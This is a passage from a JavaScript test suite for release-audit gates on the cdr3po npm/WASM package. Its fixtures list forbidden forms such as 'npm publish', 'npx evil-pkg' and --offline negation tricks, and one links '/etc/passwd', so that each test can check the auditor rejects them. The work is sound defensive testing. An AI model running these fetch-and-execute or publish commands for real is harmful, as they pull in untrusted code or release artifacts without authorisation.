      ['/usr/bin/npm', 'pack', '--dry-run', '--timing', '--no-dry-run'],
      ['/usr/bin/npm', 'pack', '--dry-run', '--color', '--no-dry-run'],
      ['/usr/bin/npm', 'pack', '--dry-run', '--a', '--b', '--c', '--dry-run=false'],
      ['/usr/bin/npm', 'pack', '--unknown-bool', '--tag', '--dry-run'],
      ['/usr/bin/npm', 'pack', '--unknown-flag', '--dry-run'],
      ['/usr/bin/npm', 'pack', '--unknown-flag', '--dry-run=true'],
    ]) {
      assert.ok(matchProhibitedCommandArgv(argv).includes('npm-pack'), `expected npm-pack violation: ${argv.join(' ')}`);
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }

    // Disabling flags following known or unknown boolean flags must still negate --offline.
    for (const argv of [
      ['/usr/bin/npm', 'install', '--offline', '--timing', '--online'],
      ['/usr/bin/npm', 'install', '--offline', '--color', '--no-offline'],
      ['/usr/bin/npm', 'install', '--offline', '--a', '--b', '--c', '--offline=false'],
      ['/usr/bin/npm', 'install', '--unknown-bool', '--registry', '--offline'],
      ['/usr/bin/npm', 'install', '--unknown-flag', '--offline'],
      ['/usr/bin/bun', 'install', '--offline', '--smol', '--online'],
      ['/usr/bin/bun', 'install', '--offline', '--a', '--b', '--c', '--offline=false'],
      ['/usr/bin/bun', 'install', '--unknown-flag', '--offline'],
    ]) {
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review4 High #3: auditNetworkTrace and auditNoUpload reject npx, npx-cli.js, and bunx', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r4-h3-'));
  try {
    // 1. Effective argv normalization and prohibited command matching.
    assert.deepEqual(
      effectiveCommandArgv(['/pinned/node', '--no-warnings', '/pinned/npx-cli.js', 'some-pkg']),
      ['npx', 'some-pkg'],
    );
    assert.deepEqual(
      effectiveCommandArgv(['/pinned/bun', 'run', '/pinned/npx-cli.cjs', 'some-pkg']),
      ['npx', 'some-pkg'],
    );
    assert.deepEqual(matchProhibitedCommandArgv(['/usr/bin/npx', 'some-pkg']), ['npx']);
    assert.deepEqual(matchProhibitedCommandArgv(['/pinned/node', '/pinned/npx-cli.js', 'some-pkg']), ['npx']);
    assert.deepEqual(matchProhibitedCommandArgv(['/usr/bin/bunx', 'some-pkg']), ['bunx']);

    // 2. Runtime auditNetworkTrace rejects descendant execve of npx, node .../npx-cli.js, and bunx.
    for (const [label, execLine] of [
      ['npx', 'execve("/usr/bin/npx", ["npx", "evil-pkg"], 0x0) = 0'],
      ['node-npx-cli', 'execve("/pinned/node", ["/pinned/node", "--no-warnings", "/pinned/npx-cli.js", "evil-pkg"], 0x0) = 0'],
      ['bunx', 'execve("/usr/bin/bunx", ["bunx", "evil-pkg"], 0x0) = 0'],
    ]) {
      const traceDir = path.join(root, `trace-${label}`);
      fs.mkdirSync(traceDir);
      const prefix = path.join(traceDir, 'trace');
      fs.writeFileSync(`${prefix}.100`, 'execve("/usr/bin/bwrap", ["/usr/bin/bwrap", "--", "/usr/bin/node", "-e", "1"], 0x0) = 0\n');
      fs.writeFileSync(`${prefix}.101`, `${execLine}\n`);
      assert.throws(
        () => auditNetworkTrace(prefix),
        /runtime process audit found 1 violation/,
        label,
      );
    }

    // 3. auditNoUpload rejects npx/bunx commands even if networkBootstrapAuthorization is APPROVED,
    //    and rejects npx/npx-cli.js/bunx in configuration files.
    for (const argv of [
      ['/usr/bin/npx', 'some-pkg'],
      ['/pinned/node', '/pinned/npx-cli.js', 'some-pkg'],
      ['/usr/bin/bunx', 'some-pkg'],
    ]) {
      assert.throws(
        () => auditNoUpload(
          {
            commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
            schema: 'cdr3po.distribution-command-manifest/1',
          },
          { networkBootstrapAuthorization: { status: 'APPROVED', commandIndexes: [0] } },
        ),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }
    for (const [index, text] of [
      'npx some-tool\n',
      'node ./lib/npx-cli.js some-tool\n',
      'bunx some-tool\n',
    ].entries()) {
      const cfg = path.join(root, `npx-cfg-${index}.sh`);
      fs.writeFileSync(cfg, text);
      assert.throws(
        () => auditNoUpload(
          { commands: [], schema: 'cdr3po.distribution-command-manifest/1' },
          { configurationFiles: [cfg] },
        ),
        /no-upload audit found 1 violation/,
        text.trim(),
      );
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review4 Medium #10: pinned distribution executables detect on-disk replacement and in-place drift', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r4-m10-'));
  let pinned;
  try {
    const executables = {
      node: path.join(root, 'node'),
      npmCli: path.join(root, 'npm-cli.js'),
      bun: path.join(root, 'bun'),
      tscCli: path.join(root, 'tsc'),
    };
    for (const [name, file] of Object.entries(executables)) {
      fs.writeFileSync(file, `#!/bin/sh\n# ${name} v1\n`, { mode: 0o700 });
    }
    pinned = openDistributionExecutables(executables, { environmentRoot: root });
    assert.match(pinned.node.identity.sha256, /^[0-9a-f]{64}$/u);
    assert.equal(pinned.node.identity.path, fs.realpathSync.native(executables.node));
    // Clean verification passes.
    verifyPinnedDistributionExecutables(pinned, executables, 'baseline');

    // Atomic rename replacement on disk is caught.
    const replacement = path.join(root, 'bun.new');
    fs.writeFileSync(replacement, '#!/bin/sh\n# bun swapped!\n', { mode: 0o700 });
    fs.renameSync(replacement, executables.bun);
    assert.throws(
      () => verifyPinnedDistributionExecutables(pinned, executables, 'after rename'),
      /pinned distribution bun executable drift after rename/,
    );

    // Re-pin and test in-place modification of the pinned inode itself.
    closePinnedFiles(pinned);
    pinned = openDistributionExecutables(executables, { environmentRoot: root });
    const orig = fs.readFileSync(executables.npmCli, 'utf8');
    fs.writeFileSync(executables.npmCli, orig.replace('v1', 'v2'));
    assert.throws(
      () => verifyPinnedDistributionExecutables(pinned, executables, 'after in-place edit'),
      /pinned distribution npmCli executable descriptor drift after in-place edit/,
    );
  } finally {
    if (pinned !== undefined) closePinnedFiles(pinned);
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review4 Medium #11: binding verifies preparation.package.manifest against packed manifest and seals all handoff files', () => {
  // 1. Mismatched preparation.package.manifest vs packed references/manifest.json is rejected.
  const manifestMismatch = createFinalCandidateFixture();
  try {
    const alternateManifestPath = path.join(manifestMismatch.root, 'alternate-manifest.json');
    fs.writeFileSync(alternateManifestPath, `${JSON.stringify({ different: true })}\n`);
    const prep = JSON.parse(fs.readFileSync(manifestMismatch.preparationReceiptPath, 'utf8'));
    prep.package.manifest = { path: alternateManifestPath, ...measurement(alternateManifestPath) };
    writeCanonicalJson(manifestMismatch.preparationReceiptPath, prep);
    const report = JSON.parse(fs.readFileSync(manifestMismatch.qualificationReportPath, 'utf8'));
    report.preparation_receipt = measurement(manifestMismatch.preparationReceiptPath);
    writeCanonicalJson(manifestMismatch.qualificationReportPath, report);
    const summary = fs.readFileSync(manifestMismatch.qualificationSummaryPath, 'utf8')
      .replace(
        /[0-9a-f]{64}/gu,
        (hash) => hash,
      );
    // Re-write summary with updated preparation receipt & report hashes.
    const contractHash = measurement(manifestMismatch.qualificationContractPath).sha256;
    const prepHash = measurement(manifestMismatch.preparationReceiptPath).sha256;
    const reportHash = measurement(manifestMismatch.qualificationReportPath).sha256;
    fs.writeFileSync(manifestMismatch.qualificationSummaryPath, `${summary}\n${contractHash}\n${prepHash}\n${reportHash}\n`);
    assert.throws(
      () => verifyFinalCandidateBinding(manifestMismatch),
      /preparation receipt manifest drift against packed candidate/,
    );
  } finally {
    removeFinalCandidateFixture(manifestMismatch.root);
  }

  // 2. Under requireHandoffSeals (expectedWorkspace set), writable adapter-mutation-matrix.json,
  //    prepared manifest, or prepared WASM must be rejected.
  for (const [label, selectTarget] of [
    ['adapter-mutation-matrix.json', (f) => f.adapterMutationEvidencePath],
    ['prepared manifest', (f) => path.join(f.packageRoot, 'references/manifest.json')],
    ['prepared WASM', (f) => path.join(f.packageRoot, 'npm/dist/cdr3po.wasm')],
  ]) {
    const fixture = createFinalCandidateFixture();
    try {
      const workspace = identifyWorkspace(fixture.root);
      const allHandoffFiles = [
        fixture.candidatePath,
        fixture.candidateReceiptPath,
        fixture.stageReceiptPath,
        fixture.actualPackJsonPath,
        fixture.qualificationContractPath,
        fixture.preparationReceiptPath,
        fixture.qualificationReportPath,
        fixture.qualificationSummaryPath,
        fixture.adapterMutationEvidencePath,
        path.join(fixture.packageRoot, 'references/manifest.json'),
        path.join(fixture.packageRoot, 'npm/dist/cdr3po.wasm'),
      ];
      for (const file of allHandoffFiles) fs.chmodSync(file, 0o444);
      // Baseline with all handoff files sealed passes.
      verifyFinalCandidateBinding({ ...fixture, expectedWorkspace: workspace });
      // Making the target writable is rejected.
      fs.chmodSync(selectTarget(fixture), 0o600);
      assert.throws(
        () => verifyFinalCandidateBinding({ ...fixture, expectedWorkspace: workspace }),
        /candidate handoff input mode drift/,
        label,
      );
    } finally {
      removeFinalCandidateFixture(fixture.root);
    }
  }
});

test('Review4 Low #22: import side-effect guards catch WebAssembly.compile*, instantiateStreaming, Module, Instance and monitor WASM reads', async () => {
  const fixture = createFinalCandidateFixture();
  try {
    const binding = verifyFinalCandidateBinding(fixture);
    const installedRoot = path.join(fixture.root, 'installed');
    fs.cpSync(fixture.packageRoot, installedRoot, { recursive: true });

    // 1. In-process consumer.mjs guard catches WebAssembly.compile, compileStreaming, instantiateStreaming, Module, Instance.
    const wasmHeader = '[0, 97, 115, 109, 1, 0, 0, 0]';
    for (const [label, snippet, pattern] of [
      ['compile', `await WebAssembly.compile(new Uint8Array(${wasmHeader}));`, /compiled WebAssembly/],
      ['compileStreaming', `await WebAssembly.compileStreaming(Promise.resolve(new Response()));`, /compiled WebAssembly/],
      ['instantiateStreaming', `await WebAssembly.instantiateStreaming(Promise.resolve(new Response()));`, /instantiated WebAssembly/],
      ['Module', `new WebAssembly.Module(new Uint8Array(${wasmHeader}));`, /WebAssembly\.Module/],
      ['Instance', `new WebAssembly.Instance({});`, /WebAssembly\.Instance/],
    ]) {
      const target = path.join(installedRoot, 'npm/dist/direct.js');
      const original = fs.readFileSync(target, 'utf8');
      fs.writeFileSync(target, `${snippet}\n${original}`);
      try {
        await assert.rejects(
          verifyInstalledRuntimeExports(installedRoot, binding),
          pattern,
          label,
        );
      } finally {
        fs.writeFileSync(target, original);
      }
    }

    // 2. Subprocess root import guard catches WebAssembly.compile and new WebAssembly.Module, and monitors npm/dist/cdr3po.wasm.
    const rootIndex = path.join(installedRoot, 'npm/dist/index.js');
    const originalRoot = fs.readFileSync(rootIndex, 'utf8');
    const capturedMonitored = [];
    const inspectRunner = markInjectedTestRunner((command, args, options) => {
      capturedMonitored.push(...(options.monitoredFileReads ?? []).map((entry) => entry.id));
      return {
        status: 0,
        stdout: Buffer.from(`${JSON.stringify({ status: 'passed', instantiations: 0, fetches: 0, workers: 0 })}\n`),
        stderr: Buffer.alloc(0),
      };
    });
    await verifyRootImportSideEffects(
      installedRoot,
      binding,
      inspectRunner,
      () => new Date('2026-12-05T00:00:00Z'),
      [],
      fixture.root,
      fixture.root,
      'npm',
      fixture.root,
    );
    assert.ok(capturedMonitored.includes('npm/dist/cdr3po.wasm'), 'root import audit must monitor npm/dist/cdr3po.wasm');

    for (const [label, snippet] of [
      ['root compile', `await WebAssembly.compile(new Uint8Array(${wasmHeader}));`],
      ['root Module', `new WebAssembly.Module(new Uint8Array(${wasmHeader}));`],
    ]) {
      fs.writeFileSync(rootIndex, `${snippet}\n${originalRoot}`);
      try {
        await assert.rejects(
          verifyRootImportSideEffects(
            installedRoot,
            binding,
            markedProcessStub(),
            () => new Date('2026-12-05T00:00:00Z'),
            [],
            fixture.root,
            fixture.root,
            'npm',
            fixture.root,
          ),
          /root import side-effect audit exited/,
          label,
        );
      } finally {
        fs.writeFileSync(rootIndex, originalRoot);
      }
    }
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('Review5 Domain D H-1: matchProhibitedCommandArgv and auditNetworkTrace catch spoofed argv[0] "npm" with node/bun execPath', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r5-h1-'));
  try {
    assert.ok(
      matchProhibitedCommandArgv(['npm', '/pinned/npm-cli.js', 'publish'], { execPath: '/usr/bin/node' }).includes('npm-publish'),
    );
    assert.ok(
      matchProhibitedCommandArgv(['npm', '/pinned/npm-cli.js', 'publish'], { execPath: '/usr/bin/bun' }).includes('npm-publish'),
    );
    assert.ok(
      matchProhibitedCommandArgv(['npm', '/pinned/npm-cli.js', 'pack'], { execPath: '/usr/bin/node' }).includes('npm-pack'),
    );
    assert.ok(
      matchProhibitedCommandArgv(['npm', 'run', '/pinned/npm-cli.js', 'unpublish', 'pkg@1.0.0'], { execPath: '/usr/bin/bun' }).includes('npm-unpublish'),
    );
    assert.ok(
      matchProhibitedCommandArgv(['npm', '/pinned/npx-cli.js', 'evil'], { execPath: '/usr/bin/node' }).includes('npx'),
    );

    for (const [label, execLine] of [
      ['node-spoofed-npm', 'execve("/usr/bin/node", ["npm", "/pinned/npm-cli.js", "publish"], 0x0) = 0'],
      ['bun-spoofed-npm', 'execve("/usr/bin/bun", ["npm", "/pinned/npm-cli.js", "publish"], 0x0) = 0'],
    ]) {
      const traceDir = path.join(root, `trace-${label}`);
      fs.mkdirSync(traceDir);
      const prefix = path.join(traceDir, 'trace');
      fs.writeFileSync(`${prefix}.100`, 'execve("/usr/bin/bwrap", ["/usr/bin/bwrap", "--", "/usr/bin/node", "-e", "1"], 0x0) = 0\n');
      fs.writeFileSync(`${prefix}.101`, `${execLine}\n`);
      assert.throws(
        () => auditNetworkTrace(prefix),
        /runtime process audit found 1 violation/,
        label,
      );
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review5 Domain D H-2: npm nopt space-separated boolean operands and --no-*=/--online= forms cannot bypass command or offline audits', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r5-h2-'));
  try {
    const prohibited = [
      [['/usr/bin/npm', '--force', 'true', 'publish'], 'npm-publish'],
      [['/usr/bin/npm', '-f', 'true', 'publish'], 'npm-publish'],
      [['/usr/bin/npm', '--yes', 'true', 'exec', 'evil'], 'npm-exec'],
      [['/usr/bin/npm', '-y', 'true', 'exec', 'evil'], 'npm-exec'],
      [['/usr/bin/npm', '--no-fund', 'true', 'publish'], 'npm-publish'],
      [['/usr/bin/npm', '--dry-run', 'false', 'pack'], 'npm-pack'],
      [['/usr/bin/npm', '--no-dry-run', 'true', 'pack'], 'npm-pack'],
      [['/usr/bin/npm', 'pack', '--dry-run', 'false'], 'npm-pack'],
      [['/usr/bin/npm', 'pack', '--dry-run', '--no-dry-run=true'], 'npm-pack'],
      [['/usr/bin/npm', 'pack', '--dry-run', '--no-dry-run', 'true'], 'npm-pack'],
      [['/usr/bin/npm', 'pack', '--dry-run', '--no-dry-run=false'], 'npm-pack'],
    ];
    for (const [argv, expectedRule] of prohibited) {
      assert.ok(
        matchProhibitedCommandArgv(argv).includes(expectedRule),
        `expected ${expectedRule}: ${argv.join(' ')}`,
      );
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }

    // Legitimate --dry-run true remains allowed.
    for (const argv of [
      ['/usr/bin/npm', 'pack', '--dry-run', 'true'],
      ['/usr/bin/npm', '--dry-run', 'true', 'pack'],
    ]) {
      assert.deepEqual(matchProhibitedCommandArgv(argv), [], argv.join(' '));
      assert.equal(
        auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }).status,
        'passed',
        argv.join(' '),
      );
    }

    // Unauthorized network bootstrap forms via space-separated false or --no-offline=/--online=.
    for (const argv of [
      ['/usr/bin/npm', '--offline', 'false', 'ci'],
      ['/usr/bin/npm', 'ci', '--offline', 'false'],
      ['/usr/bin/npm', 'ci', '--offline', '--no-offline=true'],
      ['/usr/bin/npm', 'ci', '--offline', '--no-offline=false'],
      ['/usr/bin/npm', 'ci', '--offline', '--online=true'],
      ['/usr/bin/npm', 'ci', '--offline', '--online=false'],
      ['/usr/bin/bun', 'install', '--offline', '--no-offline=true'],
      ['/usr/bin/bun', 'install', '--offline', '--online=true'],
    ]) {
      assert.throws(
        () => auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }

    // Legitimate --offline true remains allowed.
    for (const argv of [
      ['/usr/bin/npm', '--offline', 'true', 'ci'],
      ['/usr/bin/npm', 'ci', '--offline', 'true'],
    ]) {
      assert.equal(
        auditNoUpload({
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
          schema: 'cdr3po.distribution-command-manifest/1',
        }).status,
        'passed',
        argv.join(' '),
      );
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review5 Domain D H-3: verifyRootImportSideEffects closes owned pinned executable FDs on early throw and preserves pre-existing harness on EEXIST', async () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r5-h3-'));
  try {
    const countOpenFds = () => fs.readdirSync('/proc/self/fd').length;

    // 1. Early throw in rootImportRuntimeFiles must not leak pinned FDs.
    const fdsBeforeEmpty = countOpenFds();
    await assert.rejects(
      verifyRootImportSideEffects(
        path.join(root, 'missing-installed'),
        { inventory: { paths: [] } },
        () => {},
        () => new Date('2026-12-05T00:00:00Z'),
        [],
      ),
      /root import runtime inventory is missing/,
    );
    assert.equal(countOpenFds(), fdsBeforeEmpty, 'pinned executable FDs leaked on early inventory validation throw');

    // 2. Early throw in fs.writeFileSync (EEXIST) must not leak pinned FDs and must not delete pre-existing file.
    const installedRoot = path.join(root, 'installed');
    fs.mkdirSync(path.join(installedRoot, 'npm/dist'), { recursive: true });
    fs.writeFileSync(path.join(installedRoot, 'npm/dist/index.js'), 'export {};\n');
    const preExistingHarness = path.join(root, '.root-import-audit.mjs');
    fs.writeFileSync(preExistingHarness, '// pre-existing sentinel\n');
    const fdsBeforeEexist = countOpenFds();
    await assert.rejects(
      verifyRootImportSideEffects(
        installedRoot,
        { inventory: { paths: ['npm/dist/index.js'] } },
        () => {},
        () => new Date('2026-12-05T00:00:00Z'),
        [],
      ),
      { code: 'EEXIST' },
    );
    assert.equal(countOpenFds(), fdsBeforeEexist, 'pinned executable FDs leaked on harness EEXIST');
    assert.equal(
      fs.readFileSync(preExistingHarness, 'utf8'),
      '// pre-existing sentinel\n',
      'pre-existing harness file must not be removed when writeFileSync fails with EEXIST',
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review5 Domain D M-1: configuration file npm pack regex bounds per-command scan and catches --dry-run false / --no-dry-run=*', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r5-m1-'));
  try {
    const unsafeConfigs = [
      'npm pack && echo --dry-run\n',
      'npm pack; npm pack --dry-run\n',
      '{"scripts":{"a":"npm pack","b":"npm pack --dry-run"}}\n',
      'npm pack --dry-run false\n',
      'npm pack --dry-run --no-dry-run=true\n',
      'npm pack --dry-run --no-dry-run=false\n',
      'npm pack | tee --dry-run\n',
      '(npm pack) && echo --dry-run\n',
    ];
    for (const [index, text] of unsafeConfigs.entries()) {
      const cfg = path.join(root, `unsafe-${index}.txt`);
      fs.writeFileSync(cfg, text);
      assert.throws(
        () => auditNoUpload(
          { commands: [], schema: 'cdr3po.distribution-command-manifest/1' },
          { configurationFiles: [cfg] },
        ),
        /no-upload audit found 1 violation/,
        text.trim(),
      );
    }

    const safeConfigs = [
      JSON.stringify({ scripts: { a: 'npm pack --dry-run', b: 'npm pack --dry-run=true', c: 'npm pack --dry-run true' } }),
      'npm pack --dry-run && echo --no-dry-run\n',
    ];
    for (const [index, text] of safeConfigs.entries()) {
      const cfg = path.join(root, `safe-${index}.txt`);
      fs.writeFileSync(cfg, text);
      assert.equal(
        auditNoUpload(
          { commands: [], schema: 'cdr3po.distribution-command-manifest/1' },
          { configurationFiles: [cfg] },
        ).status,
        'passed',
        text.trim(),
      );
    }
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review5 Domain D M-2: buildEvidenceInventory validates symlinks before exclusion and only excludes regular files', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r5-m2-'));
  try {
    // 1. Symlink matching exclude path must still be rejected.
    const symlinkDir = path.join(root, 'symlink-case');
    fs.mkdirSync(symlinkDir);
    const linkPath = path.join(symlinkDir, 'SUMMARY.md');
    fs.symlinkSync('/etc/passwd', linkPath);
    assert.throws(
      () => buildEvidenceInventory(symlinkDir, { exclude: [linkPath] }),
      /distribution evidence contains a symlink/,
    );

    // 2. Directory matching exclude path must NOT be skipped; its files must be inventoried.
    const dirCase = path.join(root, 'dir-case');
    const disguisedDir = path.join(dirCase, 'SUMMARY.md');
    fs.mkdirSync(disguisedDir, { recursive: true });
    fs.writeFileSync(path.join(disguisedDir, 'hidden.txt'), 'secret-evidence\n');
    const dirInventory = buildEvidenceInventory(dirCase, { exclude: [disguisedDir] });
    assert.deepEqual(
      dirInventory.files.map((entry) => entry.path),
      ['SUMMARY.md/hidden.txt'],
    );

    // 3. Regular file matching exclude path is still excluded.
    const fileCase = path.join(root, 'file-case');
    fs.mkdirSync(fileCase);
    const excludedFile = path.join(fileCase, 'SUMMARY.md');
    fs.writeFileSync(excludedFile, 'summary\n');
    fs.writeFileSync(path.join(fileCase, 'keep.txt'), 'keep\n');
    const fileInventory = buildEvidenceInventory(fileCase, { exclude: [excludedFile] });
    assert.deepEqual(
      fileInventory.files.map((entry) => entry.path),
      ['keep.txt'],
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review5 Domain D M-3: validateDistributionReport enforces exact binding of invalidation.nodes.gates against toolchains.gateSources', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const binding = verifyFinalCandidateBinding(fixture);
    const storageRoot = fixture.root;
    const evidenceRoot = path.join(storageRoot, 'evidence');
    fs.mkdirSync(evidenceRoot, { recursive: true });
    const workspace = identifyWorkspace(storageRoot);
    const storedPath = path.join(storageRoot, 'candidate', binding.candidate.sha256, path.basename(fixture.candidatePath));
    fs.mkdirSync(path.dirname(storedPath), { recursive: true });
    fs.copyFileSync(fixture.candidatePath, storedPath);
    const storedCandidate = {
      path: storedPath,
      filename: path.basename(fixture.candidatePath),
      bytes: binding.candidate.bytes,
      sha1: binding.candidate.sha1,
      sha256: binding.candidate.sha256,
      sha512: binding.candidate.sha512,
      integrity: binding.candidate.integrity,
    };
    const cargoManifestPath = path.join(fixture.root, 'Cargo.toml');
    fs.writeFileSync(cargoManifestPath, '[package]\nname = "cdr3po"\nversion = "1.4.0"\n');
    const freezeRecordPath = path.join(evidenceRoot, 'freeze-record.json');
    const postFreezeAttestationPath = path.join(evidenceRoot, 'post-freeze-attestation.json');
    fs.writeFileSync(freezeRecordPath, '{}\n');
    fs.writeFileSync(postFreezeAttestationPath, '{}\n');
    const inventory = buildEvidenceInventory(evidenceRoot, { recordedRoot: evidenceRoot });
    const metadataAndRightsAudit = auditMetadataAndRights(binding, cargoManifestPath);
    const report = buildDistributionReport({
      binding,
      bindingRecord: { path: path.join(storageRoot, 'candidate-binding.json'), bytes: 1, sha256: '1'.repeat(64) },
      storageControl: workspace,
      storageFreeze: storageFreezePlan({
        binding,
        evidenceInventory: inventory,
        storedCandidate,
        freezeRecord: { path: freezeRecordPath, ...measurement(freezeRecordPath) },
        postFreezeAttestation: { path: postFreezeAttestationPath, ...measurement(postFreezeAttestationPath) },
      }),
      commands: [distributionCommandResultFixture(storageRoot)],
      commandReadAudit: distributionCommandReadAuditFixture(),
      consumers: { npm: consumerReportFixture(), bun: consumerReportFixture() },
      browser: {
        status: 'passed',
        npmCacheSeed: browserNpmCacheSeedFixture(),
        installInputs: {
          before: { packageJson: { bytes: 1, sha256: 'c'.repeat(64) }, packageLock: { bytes: 1, sha256: 'd'.repeat(64) } },
          after: { packageJson: { bytes: 1, sha256: 'c'.repeat(64) }, packageLock: { bytes: 1, sha256: 'd'.repeat(64) } },
        },
        liveInputs: {
          fixture: { bytes: 1, sha256: '6'.repeat(64) },
          queries: { 'human-igh.fa': { bytes: 1, sha256: '7'.repeat(64) }, 'mouse-igh.fa': { bytes: 1, sha256: '8'.repeat(64) } },
          tooling: {
            'browser_example_playwright.py': { bytes: 1, sha256: '9'.repeat(64) },
            'browser_example_smoke.mjs': { bytes: 1, sha256: 'a'.repeat(64) },
            'serve-browser-example.mjs': { bytes: 1, sha256: 'b'.repeat(64) },
          },
        },
      },
      inventory: { status: 'passed' },
      leakAudit: { status: 'passed' },
      metadataAndRightsAudit,
      noUploadAudit: { status: 'passed' },
      generatedEvidenceLeakAudit: { status: 'passed' },
      toolchains: distributionToolchainFixture(),
      checks: distributionPhaseChecks(binding),
      startedAt: '2026-11-28T12:00:00.000Z',
      checksCompletedAt: '2026-11-28T12:01:00.000Z',
    });

    const baseline = JSON.parse(JSON.stringify(report));
    assert.doesNotThrow(() => validateDistributionReport(baseline));

    const forged = JSON.parse(JSON.stringify(report));
    forged.invalidation.nodes.gates = { schema: 'forged', files: { 'fake.mjs': {} } };
    assert.throws(
      () => validateDistributionReport(forged),
      /distribution invalidation gates binding drift/,
    );

    const schemaDrifted = JSON.parse(JSON.stringify(report));
    schemaDrifted.invalidation.nodes.gates.schema = 'cdr3po.distribution-gate-source-identities/999';
    assert.throws(
      () => validateDistributionReport(schemaDrifted),
      /distribution invalidation gates binding drift/,
    );

    const filesDrifted = JSON.parse(JSON.stringify(report));
    const firstGate = Object.keys(filesDrifted.invalidation.nodes.gates.files)[0];
    filesDrifted.invalidation.nodes.gates.files[firstGate].sha256 = '0'.repeat(64);
    assert.throws(
      () => validateDistributionReport(filesDrifted),
      /distribution invalidation gates binding drift/,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('Review5 Domain D L-1: auditNoUpload catches bun a alias as unauthorized network bootstrap', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r5-l1-'));
  try {
    assert.throws(
      () => auditNoUpload({
        commands: [{ argv: ['/usr/bin/bun', 'a', 'left-pad'], cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
        schema: 'cdr3po.distribution-command-manifest/1',
      }),
      /no-upload audit found 1 violation/,
    );
    assert.equal(
      auditNoUpload({
        commands: [{ argv: ['/usr/bin/bun', 'a', '--offline', 'left-pad'], cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
        schema: 'cdr3po.distribution-command-manifest/1',
      }).status,
      'passed',
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test('Review5 Domain D L-2: storedCandidatePath rejects empty, dot, dot-dot, and multi-component filenames', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r5-l2-'));
  try {
    const workspace = identifyWorkspace(root);
    const sha256 = 'a'.repeat(64);
    for (const filename of ['', '.', '..', 'sub/pkg.tgz', '/abs.tgz', null]) {
      assert.throws(
        () => storedCandidatePath(workspace, { sha256, filename }),
        /candidate filename must be a single path component/,
        String(filename),
      );
    }
    assert.equal(
      storedCandidatePath(workspace, { sha256, filename: 'axonflux-cdr3po-wasm-1.4.0.tgz' }),
      path.join(workspace.root, 'candidate', sha256, 'axonflux-cdr3po-wasm-1.4.0.tgz'),
    );
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

function writeTarOctal(buffer, offset, length, value) {
  const text = value.toString(8).padStart(length - 1, '0');
  buffer.write(text, offset, length - 1, 'ascii');
  buffer[offset + length - 1] = 0;
}

function padding(size) {
  return (512 - (size % 512)) % 512;
}

function artifactIdentity(bytes) {
  return {
    bytes: bytes.length,
    integrity: `sha512-${crypto.createHash('sha512').update(bytes).digest('base64')}`,
    sha1: crypto.createHash('sha1').update(bytes).digest('hex'),
    sha256: crypto.createHash('sha256').update(bytes).digest('hex'),
    sha512: crypto.createHash('sha512').update(bytes).digest('hex'),
  };
}

function sha256Bytes(bytes) {
  return crypto.createHash('sha256').update(bytes).digest('hex');
}

function measurement(file) {
  const bytes = fs.readFileSync(file);
  return { bytes: bytes.length, sha256: crypto.createHash('sha256').update(bytes).digest('hex') };
}

function relativeSpecifier(projectRoot, candidatePath) {
  const relative = path.relative(projectRoot, path.resolve(candidatePath)).split(path.sep).join('/');
  return relative.startsWith('.') ? relative : `./${relative}`;
}

function canonicalJson(value) {
  return `${JSON.stringify(canonical(value), null, 2)}\n`;
}

function writeCanonicalJson(file, value) {
  if (fs.existsSync(file) && (fs.statSync(file).mode & 0o222) === 0) {
    fs.chmodSync(file, 0o600);
    try { fs.writeFileSync(file, canonicalJson(value)); } finally { fs.chmodSync(file, 0o444); }
    return;
  }
  fs.writeFileSync(file, canonicalJson(value));
}

function canonical(value) {
